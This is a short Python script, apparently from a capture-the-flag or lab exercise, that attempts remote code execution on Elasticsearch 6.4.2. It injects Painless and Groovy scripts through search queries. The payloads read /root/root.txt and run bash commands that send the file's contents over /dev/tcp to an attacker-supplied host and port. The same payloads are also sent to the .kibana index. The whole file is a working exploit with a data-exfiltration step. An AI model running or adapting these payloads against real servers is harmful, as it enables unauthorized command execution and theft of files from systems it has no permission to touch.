"""Pruebas de scripting en Elasticsearch 6.4.2 (posible RCE vía Painless/Groovy)."""
import sys, requests, json

ES = sys.argv[1] if len(sys.argv) > 1 else 'http://10.80.173.184:9200'
LHOST = sys.argv[2] if len(sys.argv) > 2 else '192.168.130.56'
LPORT = sys.argv[3] if len(sys.argv) > 3 else '8080'

# Script Painless simple para probar ejecución
script_tests = [
    # Painless: leer archivo
    {"script": {"source": "def f = new java.io.File('/root/root.txt'); f.text", "lang": "painless"}},
    # Painless: ejecutar comando
    {"script": {"source": "def p = new java.lang.ProcessBuilder('bash','-c','cat /root/root.txt > /dev/tcp/" + LHOST + "/" + LPORT + "').start(); p.waitFor(); p.toString()", "lang": "painless"}},
    # Groovy (si está habilitado)
    {"script": {"source": "def p = 'bash -c \"cat /root/root.txt > /dev/tcp/" + LHOST + "/" + LPORT + "\"'.execute(); p.waitFor()", "lang": "groovy"}},
]

headers = {'Content-Type': 'application/json', 'kbn-xsrf': 'true'}

for i, s in enumerate(script_tests):
    print(f'\n=== Test {i+1}: {s["script"]["lang"]} ===')
    body = {
        "size": 0,
        "script_fields": {
            "myscript": s["script"]
        },
        "query": {"match_all": {}}
    }
    try:
        r = requests.post(ES + '/messages/_search', json=body, timeout=20, headers=headers)
        print(f'  HTTP {r.status_code} | {r.text[:500]}')
    except Exception as e:
        print(f'  ERROR: {e}')

    # También probar en el índice .kibana
    try:
        r = requests.post(ES + '/.kibana/_search', json=body, timeout=20, headers=headers)
        print(f'  .kibana HTTP {r.status_code} | {r.text[:200]}')
    except Exception as e:
        print(f'  .kibana ERROR: {e}')
